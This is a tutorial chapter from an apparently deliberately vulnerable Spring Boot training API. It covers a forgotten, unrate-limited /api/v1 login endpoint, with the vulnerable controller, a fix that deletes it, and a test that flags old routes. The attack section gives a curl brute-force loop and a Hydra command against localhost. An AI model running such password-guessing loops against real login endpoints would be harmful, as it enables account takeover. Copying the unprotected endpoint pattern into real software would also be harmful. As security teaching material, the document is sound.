# Improper Inventory Management

**Category:** [API9:2023 Improper Inventory Management](https://owasp.org/API-Security/editions/2023/en/0xa9-improper-inventory-management/) (OWASP API Security Top 10), CWE-1059 (Insufficient Technical Documentation).

**Impact:** An old version of an endpoint stays online without the fix that was applied to the current one, so an attack that the current API blocks still works against the forgotten version.

In the other flaws, the code was wrong. Here the current code is correct. The
problem is that an older version of an endpoint is still running, nobody
remembers it, and the fix that was added to the current route was never applied
to the old one. Both versions talk to the same database, so fixing only the new
one protects nothing.

## The vulnerable code

The current login lives in `AuthController` and, since the [rate limiting
fix](06-rate-limiting.md), it blocks brute force after five failed attempts. But
a second controller was left behind at `/api/v1`, with the login as it was
*before* that fix:

```java
@RestController
@RequestMapping("/api/v1")
public class LegacyAuthController {
    private final UserRepository userRepository;
    private final JwtService jwtService;

    public LegacyAuthController(UserRepository userRepository, JwtService jwtService) {
        this.userRepository = userRepository;
        this.jwtService = jwtService;
    }

    @PostMapping("/login")
    public String loginUser(@RequestBody LoginRequest loginRequest) {
        BCryptPasswordEncoder encoder = new BCryptPasswordEncoder();
        User user = userRepository.findByName(loginRequest.name())
            .orElseThrow(() -> new ResponseStatusException(HttpStatus.UNAUTHORIZED));
        if (encoder.matches(loginRequest.password(), user.getPasswordHash())) {
            return jwtService.createToken(loginRequest.name());
        }
        throw new ResponseStatusException(HttpStatus.UNAUTHORIZED);
    }
}
```

There is no `LoginAttemptService`, no counter and no `429`. On its own this code
is not even badly written. What makes it dangerous is that it is invisible: it is
not in the README, not in any test and not in any list of routes that someone
would review. Nobody knows it is there.

## The attack

The same wordlist is thrown at both routes. The correct password, `letmein`, is
placed at position 7 on purpose, past the limit of five attempts, so that the
difference between the two versions shows:

```bash
printf '123456\npassword\nwrong\npetname\nhellomom\nqwerty\nletmein\nadmin\n' > passwords.txt
```

Against the current login, the attack dies at the sixth attempt and never
reaches `letmein`:

```bash
i=0; while read p; do
  i=$((i+1))
  code=$(curl -s -o /dev/null -w "%{http_code}" -X POST localhost:8080/api/login \
    -H 'Content-Type: application/json' --data "{\"name\":\"alice\",\"password\":\"$p\"}")
  echo "attempt $i ($p) -> HTTP $code"
done < passwords.txt
```

```
attempt 1 (123456)   -> HTTP 401
attempt 2 (password) -> HTTP 401
attempt 3 (wrong)    -> HTTP 401
attempt 4 (petname)  -> HTTP 401
attempt 5 (hellomom) -> HTTP 401
attempt 6 (qwerty)   -> HTTP 429
attempt 7 (letmein)  -> HTTP 429
attempt 8 (admin)    -> HTTP 429
```

The same loop against the forgotten route (`/api/v1/login`) has nothing to stop
it, so it tries every password and finds the right one:

```
attempt 6 (qwerty)   -> HTTP 401
attempt 7 (letmein)  -> HTTP 200
```

![Same wordlist against both routes: /api/login blocks at the 6th try, /api/v1/login returns 200 for letmein](images/inventory-attack.png)

Same attack, same password, same database. One door holds and the other does
not.

A real brute-force tool such as [Hydra](https://github.com/vanhauser-thc/thc-hydra)
cracks the forgotten route the same way:

```bash
hydra -l alice -P passwords.txt -s 8080 localhost \
  http-post-form "/api/v1/login:{\"name\"\:\"alice\",\"password\"\:\"^PASS^\"}:H=Content-Type\: application/json:F=Unauthorized" -f
```

(Hydra is not reliable against the *fixed* route: the `429` response has no body
with the word it looks for, so it reports a false positive. The curl loop above
tells the truth on both routes.)

## The fix

Nobody uses this endpoint, so the fix is to delete it. What does not exist cannot
be attacked.

```bash
git rm src/main/java/com/educrr06/breakfixapi/LegacyAuthController.java
```

After that, `/api/v1/login` returns `404` for every password, `letmein`
included.

![After deleting the controller, every request to /api/v1/login returns 404](images/inventory-fixed.png)

In this project I could delete it outright. In a real company you cannot always
do that, because old clients may still call the old version. There the plan would
be to give the old version the same protection as the new one, announce a
retirement date and switch it off on that date. But the real goal is still the
same: no dead code and no undocumented versions left running.

## The test

Deleting one endpoint is easy. The real flaw is that nobody knew it was there, so
the test should catch *any* forgotten version, not only this one coming back.

Instead of calling a URL, the test asks Spring for the whole inventory of
registered routes and fails if any of them belongs to an old version
(`/api/v1`):

```java
@SpringBootTest
public class InventoryTest {

    @Autowired
    @Qualifier("requestMappingHandlerMapping")
    private RequestMappingHandlerMapping mapping;

    @Test
    void testOldEndpoints() {
        mapping.getHandlerMethods().keySet().forEach((key) -> {
            if (key.getPathPatternsCondition() == null) {
                return;
            }
            Set<PathPattern> urls = key.getPathPatternsCondition().getPatterns();
            urls.forEach((url) -> {
                if (url.getPatternString().startsWith("/api/v1")) {
                    throw new RuntimeException("Old endpoint found: " + url.getPatternString());
                }
            });
        });
    }
}
```

On the vulnerable branch it fails with `Old endpoint found: /api/v1/login`. On
`main`, with the controller deleted, it passes. And if anyone adds another
`/api/v1` endpoint next year, it fails again, even if the endpoint has a
different name.

## What I learned

- **The flaw is not the old code, it is not knowing it is there.** The legacy
  login was ordinary code. It became a vulnerability only because it was
  invisible and missed the fix that the current route received. A missing
  inventory is the real problem.
- **Fixing one copy is not fixing the bug.** When the same logic lives in two
  places, a fix applied to one is a fix that does not apply to the other. Every
  duplicated endpoint is another place where a patch can be forgotten.
- **A test can watch the inventory, not just a URL.** `RequestMappingHandlerMapping`
  exposes every route the application registers, so a test can assert something
  about the whole surface of the API instead of poking one address.
- **One flaw left a trace that bit the next one.** Writing this test, Spring
  refused to inject the route mapping: there were *two* beans of type
  `RequestMappingHandlerMapping`. The second one came from the Actuator
  dependency that the [previous flaw](08-actuator-misconfiguration.md) left
  installed. `@Qualifier("requestMappingHandlerMapping")` picks the one for the
  normal controllers. It is a small reminder that in a real repo the flaws do not
  live in isolation.
